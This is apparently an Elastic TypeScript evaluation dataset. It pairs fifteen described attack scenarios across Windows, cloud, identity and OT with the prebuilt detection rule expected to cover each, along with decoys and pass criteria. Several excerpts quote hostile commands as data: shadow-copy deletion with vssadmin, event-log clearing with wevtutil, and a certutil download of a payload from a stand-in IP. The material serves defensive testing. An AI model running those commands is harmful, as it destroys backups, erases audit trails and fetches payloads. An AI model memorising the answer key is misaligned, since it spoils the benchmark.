/*
 * Copyright Elasticsearch B.V. and/or licensed to Elasticsearch B.V. under one
 * or more contributor license agreements. Licensed under the Elastic License
 * 2.0; you may not use this file except in compliance with the Elastic License
 * 2.0.
 */

import type { CoverageExample } from '../src/types';
import { gap } from './gap';

const ENDPOINT_PROCESS_INDEX = 'logs-endpoint.events.process-*';
const CLOUDTRAIL_INDEX = 'logs-aws.cloudtrail-*';
const OKTA_INDEX = 'logs-okta.system-*';

/**
 * Gaps outside Linux: Windows, cloud and identity gaps that only an Elastic prebuilt rule
 * covers, and gaps that no rule covers. No rule is installed.
 *
 * The answer key was written by an agent from the `security_detection_engine` 9.6.6 catalog,
 * not by the product team. It needs a product review before it is used to rank models.
 */
export const breadthDataset: CoverageExample[] = [
  {
    input: {
      gapId: 'BR-01',
      indicator: gap({
        title:
          'Inhibit System Recovery (T1490): Ransomware operators delete volume shadow copies with vssadmin before encryption',
        threat:
          'Before the encryptor starts, the operator runs vssadmin.exe from an elevated cmd.exe on file servers and workstations to delete every volume shadow copy, so the victim cannot restore files from local snapshots.',
        techniques: [
          { id: 'T1490', name: 'Inhibit System Recovery' },
          { id: 'T1486', name: 'Data Encrypted for Impact' },
        ],
        dataSources: [ENDPOINT_PROCESS_INDEX],
        severity: 'high',
        excerpt: 'cmd.exe /c vssadmin.exe delete shadows /all /quiet',
      }),
    },
    output: {
      verdict: 'prebuilt_available',
      primaryRule: {
        ruleId: 'b5ea4bfe-a1b2-421f-9d47-22a75a6f2921',
        name: 'Volume Shadow Copy Deleted or Resized via VssAdmin',
      },
      alternateRuleNames: [],
      decoyRuleNames: [
        'Volume Shadow Copy Deletion via WMIC',
        'Volume Shadow Copy Deletion via PowerShell',
      ],
    },
    metadata: {
      difficulty: 'easy',
      whatItTests:
        'Windows ransomware precursor with a named utility. Sibling rules detect the same goal through WMIC and PowerShell.',
      passCriteria:
        'The vssadmin rule. The WMIC or PowerShell rule is a fail: neither matches vssadmin.exe.',
    },
  },
  {
    input: {
      gapId: 'BR-02',
      indicator: gap({
        title:
          'Indicator Removal: Clear Windows Event Logs (T1070.001): Operators clear the Security and System logs with wevtutil after lateral movement',
        threat:
          'After moving to a domain controller, the operator runs wevtutil.exe cl Security and wevtutil.exe cl System to erase logon and service install records. The Security channel writes an audit-log-cleared event when it is cleared.',
        techniques: [{ id: 'T1070.001', name: 'Clear Windows Event Logs' }],
        dataSources: [ENDPOINT_PROCESS_INDEX, 'logs-system.security*'],
        severity: 'high',
        excerpt: 'wevtutil.exe cl Security',
      }),
    },
    output: {
      verdict: 'prebuilt_available',
      primaryRule: {
        ruleId: 'd331bbe2-6db4-4941-80a5-8270db72eb61',
        name: 'Clearing Windows Event Logs',
      },
      alternateRuleNames: ['Windows Event Logs Cleared'],
      decoyRuleNames: ['PowerShell Script Block Logging Disabled'],
    },
    metadata: {
      difficulty: 'easy',
      whatItTests:
        'Two rules detect the same behavior on the two data sources the gap names: the wevtutil process start and the log-cleared event.',
      passCriteria: 'Either log clearing rule.',
    },
  },
  {
    input: {
      gapId: 'BR-03',
      indicator: gap({
        title:
          'Ingress Tool Transfer (T1105): certutil downloads a second-stage payload from a remote web server',
        threat:
          'A phishing loader on Windows workstations runs certutil.exe with -urlcache -split -f to fetch an encoded payload from an attacker web server, then runs certutil -decode to write an executable into the user temp folder.',
        techniques: [
          { id: 'T1105', name: 'Ingress Tool Transfer' },
          { id: 'T1140', name: 'Deobfuscate/Decode Files or Information' },
        ],
        dataSources: [ENDPOINT_PROCESS_INDEX, 'logs-endpoint.events.network-*'],
        severity: 'medium',
        excerpt: 'certutil.exe -urlcache -split -f http://203.0.113.24/inv.txt %TEMP%\\inv.txt',
      }),
    },
    output: {
      verdict: 'prebuilt_available',
      primaryRule: {
        ruleId: 'fd70c98a-c410-42dc-a2e3-761c71848acf',
        name: 'Suspicious CertUtil Commands',
      },
      alternateRuleNames: ['Network Connection via Certutil'],
      decoyRuleNames: [
        'Potential File Transfer via Curl for Windows',
        'Remote File Download via Desktopimgdownldr Utility',
      ],
    },
    metadata: {
      difficulty: 'medium',
      whatItTests:
        'A LOLBin download seen in process and network events. Other download-utility rules name other binaries.',
      passCriteria: 'The certutil command rule or the certutil network rule.',
    },
  },
  {
    input: {
      gapId: 'BR-04',
      indicator: gap({
        title:
          'OS Credential Dumping: DCSync (T1003.006): A user account requests directory replication from a domain controller',
        threat:
          'With a compromised helpdesk account that was given replication rights, the operator runs a DCSync tool from a workstation to pull the krbtgt and administrator password hashes. The domain controller logs Windows Security event 4662 for the DS-Replication-Get-Changes and DS-Replication-Get-Changes-All rights, with a user account as the subject instead of a domain controller machine account.',
        techniques: [{ id: 'T1003.006', name: 'DCSync' }],
        dataSources: ['logs-system.security*'],
        severity: 'critical',
      }),
    },
    output: {
      verdict: 'prebuilt_available',
      primaryRule: {
        ruleId: '9f962927-1a4f-45f3-a57b-287f2c7029c1',
        name: 'Potential Credential Access via DCSync',
      },
      alternateRuleNames: ['First Time Seen Account Performing DCSync'],
      decoyRuleNames: ['NTDS or SAM Database File Copied', 'NTDS Dump via Wbadmin'],
    },
    metadata: {
      difficulty: 'medium',
      whatItTests:
        'Credential theft over the replication protocol. NTDS file copy rules detect another way to reach the same hashes.',
      passCriteria: 'Either DCSync rule. An NTDS file copy rule is a fail.',
    },
  },
  {
    input: {
      gapId: 'BR-05',
      indicator: gap({
        title:
          'Impair Defenses: Disable or Modify Cloud Logs (T1562.008): CloudTrail trail stopped after an access key leak',
        threat:
          'With a leaked long-term access key, the actor called StopLogging on the organization trail in us-east-1, then created IAM users over the next hour. The trail was not deleted or reconfigured, so it still shows in the console.',
        techniques: [
          { id: 'T1562.008', name: 'Disable or Modify Cloud Logs' },
          { id: 'T1078.004', name: 'Cloud Accounts' },
        ],
        dataSources: [CLOUDTRAIL_INDEX],
        severity: 'high',
        excerpt: '"eventSource": "cloudtrail.amazonaws.com", "eventName": "StopLogging"',
      }),
    },
    output: {
      verdict: 'prebuilt_available',
      primaryRule: {
        ruleId: '1aa8fa52-44a7-4dae-b058-f3333b91c8d7',
        name: 'AWS CloudTrail Log Suspended',
      },
      alternateRuleNames: [],
      decoyRuleNames: [
        'AWS CloudTrail Log Deleted',
        'AWS CloudTrail Log Updated',
        'AWS CloudTrail Management Events Disabled via PutEventSelectors',
      ],
    },
    metadata: {
      difficulty: 'medium',
      whatItTests: 'Four CloudTrail tampering rules, one per API call. The gap names StopLogging.',
      passCriteria:
        'The StopLogging rule. A rule for DeleteTrail, UpdateTrail or event selectors is a fail.',
    },
  },
  {
    input: {
      gapId: 'BR-06',
      indicator: gap({
        title:
          'Transfer Data to Cloud Account (T1537): EBS snapshot of a database volume shared with an unknown AWS account',
        threat:
          'The actor created a snapshot of the production database EBS volume and added create-volume permission on it for an AWS account outside the organization. The snapshot was then copied into that account.',
        techniques: [{ id: 'T1537', name: 'Transfer Data to Cloud Account' }],
        dataSources: [CLOUDTRAIL_INDEX],
        severity: 'high',
      }),
    },
    output: {
      verdict: 'prebuilt_available',
      primaryRule: {
        ruleId: '4182e486-fc61-11ee-a05d-f661ea17fbce',
        name: 'AWS EC2 EBS Snapshot Shared or Made Public',
      },
      alternateRuleNames: [],
      decoyRuleNames: [
        'AWS RDS DB Snapshot Shared with Another Account',
        'AWS EC2 EBS Snapshot Access Removed',
        'AWS EC2 EBS Snapshot Created by Rare User',
      ],
    },
    metadata: {
      difficulty: 'medium',
      whatItTests:
        'Snapshot sharing on EBS, not RDS. Decoys cover the RDS variant, the reverse change and the snapshot creation.',
      passCriteria: 'The EBS sharing rule. The RDS rule or the creation rule is a fail.',
    },
  },
  {
    input: {
      gapId: 'BR-07',
      indicator: gap({
        title:
          'Data from Cloud Storage (T1530): Azure storage account opened to anonymous blob access before data theft',
        threat:
          'A compromised identity with the Contributor role updated a storage account that holds database backups and set allowBlobPublicAccess to true. It then set one container to anonymous blob read and listed its contents from an external IP. Azure activity logs record both writes.',
        techniques: [{ id: 'T1530', name: 'Data from Cloud Storage' }],
        dataSources: ['logs-azure.activitylogs-*'],
        severity: 'high',
      }),
    },
    output: {
      verdict: 'prebuilt_available',
      primaryRule: {
        ruleId: '4c5a4e8b-3f2d-4a6e-9b5c-7d8f9e0a1b2c',
        name: 'Azure Storage Account Blob Public Access Enabled',
      },
      alternateRuleNames: ['Azure Blob Storage Container Access Level Modified'],
      decoyRuleNames: [
        'Azure Storage Account Key Regenerated',
        'Azure Blob Storage Permissions Modified',
      ],
    },
    metadata: {
      difficulty: 'medium',
      whatItTests:
        'Two steps of one exposure, each with its own rule: the account setting and the container access level.',
      passCriteria: 'Either public access rule. A key or RBAC permission rule is a fail.',
    },
  },
  {
    input: {
      gapId: 'BR-08',
      indicator: gap({
        title:
          'Impair Defenses: Disable or Modify Cloud Logs (T1562.008): GCP log export sink to the security project deleted',
        threat:
          'An actor with a stolen service account key deleted the Cloud Logging sink that exports audit logs from the payments project to the central security project. Audit logs written after the deletion no longer reach the SIEM.',
        techniques: [{ id: 'T1562.008', name: 'Disable or Modify Cloud Logs' }],
        dataSources: ['logs-gcp.audit-*'],
        severity: 'high',
      }),
    },
    output: {
      verdict: 'prebuilt_available',
      primaryRule: {
        ruleId: '51859fa0-d86b-4214-bf48-ebb30ed91305',
        name: 'GCP Logging Sink Deletion',
      },
      alternateRuleNames: [],
      decoyRuleNames: ['GCP Logging Sink Modification', 'GCP Logging Bucket Deletion'],
    },
    metadata: {
      difficulty: 'easy',
      whatItTests: 'GCP logging tampering. Sibling rules cover sink updates and bucket deletion.',
      passCriteria: 'The sink deletion rule.',
    },
  },
  {
    input: {
      gapId: 'BR-09',
      indicator: gap({
        title:
          'Multi-Factor Authentication Request Generation (T1621): Repeated Okta Verify push requests until the user approves',
        threat:
          "With a phished password, the actor started more than 20 sign-ins for one user within ten minutes. The user denied the first Okta Verify push notifications, then approved one, and a session started from the actor's IP.",
        techniques: [
          { id: 'T1621', name: 'Multi-Factor Authentication Request Generation' },
          { id: 'T1078.004', name: 'Cloud Accounts' },
        ],
        dataSources: [OKTA_INDEX],
        severity: 'high',
      }),
    },
    output: {
      verdict: 'prebuilt_available',
      primaryRule: {
        ruleId: '97a8e584-fd3b-421f-9b9d-9c9d9e57e9d7',
        name: 'Potentially Successful Okta MFA Bombing via Push Notifications',
      },
      alternateRuleNames: ['Potential Okta MFA Bombing via Push Notifications'],
      decoyRuleNames: [
        'Attempts to Brute Force an Okta User Account',
        'Attempted Bypass of Okta MFA',
      ],
    },
    metadata: {
      difficulty: 'medium',
      whatItTests:
        'Two push fatigue rules: one for the attempt, one for an attempt that ends in a sign-in. The gap says the user approved.',
      passCriteria:
        'Either push fatigue rule, best the successful one. A brute force rule is a fail.',
    },
  },
  {
    input: {
      gapId: 'BR-10',
      indicator: gap({
        title:
          'Account Manipulation: Additional Cloud Credentials (T1098.001): Temporary Access Pass issued for an executive by a compromised admin',
        threat:
          'A compromised account with the Authentication Administrator role created a Temporary Access Pass for a finance executive. The actor signed in with the pass, which skipped the existing MFA method, and registered a new authenticator app before the pass expired. Entra ID audit logs record the pass creation.',
        techniques: [
          { id: 'T1098.001', name: 'Additional Cloud Credentials' },
          { id: 'T1556.006', name: 'Multi-Factor Authentication' },
        ],
        dataSources: ['logs-azure.auditlogs-*'],
        severity: 'high',
      }),
    },
    output: {
      verdict: 'prebuilt_available',
      primaryRule: {
        ruleId: 'd0088204-675b-4175-bf07-1665da2d4810',
        name: 'Entra ID Temporary Access Pass Created for User',
      },
      alternateRuleNames: [],
      decoyRuleNames: [
        'Entra ID MFA Disabled for User',
        'Entra ID FIDO2 Passkey Credential Registered',
      ],
    },
    metadata: {
      difficulty: 'medium',
      whatItTests:
        'Entra ID MFA bypass with a credential type that has its own rule. Other authentication method rules are near misses.',
      passCriteria: 'The Temporary Access Pass rule.',
    },
  },
  {
    input: {
      gapId: 'BR-11',
      indicator: gap({
        title:
          'Account Manipulation (T1098): Google Workspace domain-wide delegation granted to an unknown OAuth client',
        threat:
          "A super administrator account, signed in from a new ASN, authorized domain-wide delegation for an OAuth client ID that belongs to a service account in an unknown Google Cloud project. The granted scopes include full Gmail and Drive access, so the client can read any user's mail without that user's password. The Admin console audit log records the authorization.",
        techniques: [
          { id: 'T1098', name: 'Account Manipulation' },
          { id: 'T1114.002', name: 'Remote Email Collection' },
        ],
        dataSources: ['logs-google_workspace.admin-*'],
        severity: 'high',
      }),
    },
    output: {
      verdict: 'prebuilt_available',
      primaryRule: {
        ruleId: 'acbc8bb9-2486-49a8-8779-45fb5f9a93ee',
        name: 'Google Workspace API Access Granted via Domain-Wide Delegation',
      },
      alternateRuleNames: [],
      decoyRuleNames: [
        'Application Added to Google Workspace Domain',
        'First Time Seen Google Workspace OAuth Login from Third-Party Application',
      ],
    },
    metadata: {
      difficulty: 'medium',
      whatItTests:
        'Google Workspace persistence through API delegation. Marketplace app and OAuth sign-in rules look related.',
      passCriteria: 'The domain-wide delegation rule.',
    },
  },
  {
    input: {
      gapId: 'BR-12',
      indicator: gap({
        title:
          'Valid Accounts: Cloud Accounts (T1078.004): Okta session impersonation of an IT administrator',
        threat:
          "The Okta system log shows an impersonation session started for an IT administrator account outside business hours. No support case was open. An impersonated session carries the administrator's permissions without the password or MFA.",
        techniques: [
          { id: 'T1078.004', name: 'Cloud Accounts' },
          { id: 'T1550', name: 'Use Alternate Authentication Material' },
        ],
        dataSources: [OKTA_INDEX],
        severity: 'high',
      }),
    },
    output: {
      verdict: 'prebuilt_available',
      primaryRule: {
        ruleId: 'cdbebdc1-dc97-43c6-a538-f26a20c0a911',
        name: 'Okta User Session Impersonation',
      },
      alternateRuleNames: [],
      decoyRuleNames: [
        'Okta User Assigned Administrator Role',
        'Okta Sign-In Events via Third-Party IdP',
      ],
    },
    metadata: {
      difficulty: 'medium',
      whatItTests:
        'An Okta admin feature abused for access. Role and sign-in rules on the same log are near misses.',
      passCriteria: 'The session impersonation rule.',
    },
  },
  {
    input: {
      gapId: 'BR-13',
      indicator: gap({
        title:
          'Modify Parameter (T0836): Modbus writes to PLC holding registers from a non-engineering workstation',
        threat:
          'A workstation on the plant office network sent Modbus/TCP Write Multiple Registers requests (function code 16) to the PLC that controls the chlorine dosing pumps. Only the two engineering workstations normally write to this PLC. Zeek on the OT network span port records each Modbus request.',
        techniques: [
          { id: 'T0836', name: 'Modify Parameter' },
          { id: 'T0855', name: 'Unauthorized Command Message' },
        ],
        dataSources: ['logs-zeek.modbus-*'],
        severity: 'critical',
      }),
    },
    output: {
      verdict: 'no_coverage',
      alternateRuleNames: [],
      decoyRuleNames: ['First Seen External MQTT Broker Connection'],
    },
    metadata: {
      difficulty: 'medium',
      whatItTests:
        'An industrial protocol behavior. No prebuilt rule reads Modbus fields, and network rules on other Zeek logs do not detect a register write.',
      passCriteria: 'no_coverage.',
    },
  },
  {
    input: {
      gapId: 'BR-14',
      indicator: gap({
        title:
          'Account Manipulation (T1098): RACF SPECIAL attribute granted to a batch user ID on z/OS',
        threat:
          'On the production z/OS system, an ALTUSER command gave the SPECIAL attribute to the batch user ID that runs the nightly payroll jobs. SPECIAL gives full control of the RACF database. The change appears in SMF type 80 records that are forwarded to Elastic over syslog.',
        techniques: [{ id: 'T1098', name: 'Account Manipulation' }],
        dataSources: ['logs-zos.smf-*'],
        severity: 'high',
      }),
    },
    output: {
      verdict: 'no_coverage',
      alternateRuleNames: [],
      decoyRuleNames: [
        'Okta User Assigned Administrator Role',
        'Entra ID Privileged Role Assigned to Another Account',
      ],
    },
    metadata: {
      difficulty: 'medium',
      whatItTests:
        'A privilege grant on a platform no prebuilt rule reads. Role assignment rules for identity providers share only the technique.',
      passCriteria: 'no_coverage.',
    },
  },
  {
    input: {
      gapId: 'BR-15',
      indicator: gap({
        title:
          'Exfiltration to Cloud Storage (T1567.002): Snowflake tables unloaded to an external stage with stolen credentials',
        threat:
          'A Snowflake user without MFA signed in from a VPS provider with a password stolen by an infostealer. The session listed tables, created a temporary external stage that points to an S3 bucket outside the company, and ran COPY INTO that stage for the customer and orders tables. The Snowflake query history is the only record.',
        techniques: [
          { id: 'T1567.002', name: 'Exfiltration to Cloud Storage' },
          { id: 'T1078', name: 'Valid Accounts' },
        ],
        dataSources: ['logs-snowflake.query_history-*'],
        severity: 'critical',
      }),
    },
    output: {
      verdict: 'no_coverage',
      alternateRuleNames: [],
      decoyRuleNames: [
        'AWS S3 Bucket Policy Added to Share with External Account',
        'M365 OneDrive/SharePoint Excessive File Downloads',
      ],
    },
    metadata: {
      difficulty: 'medium',
      whatItTests:
        'Data theft from a SaaS data warehouse that no prebuilt rule reads. The S3 bucket belongs to the actor, so CloudTrail rules see nothing.',
      passCriteria: 'no_coverage.',
    },
  },
];
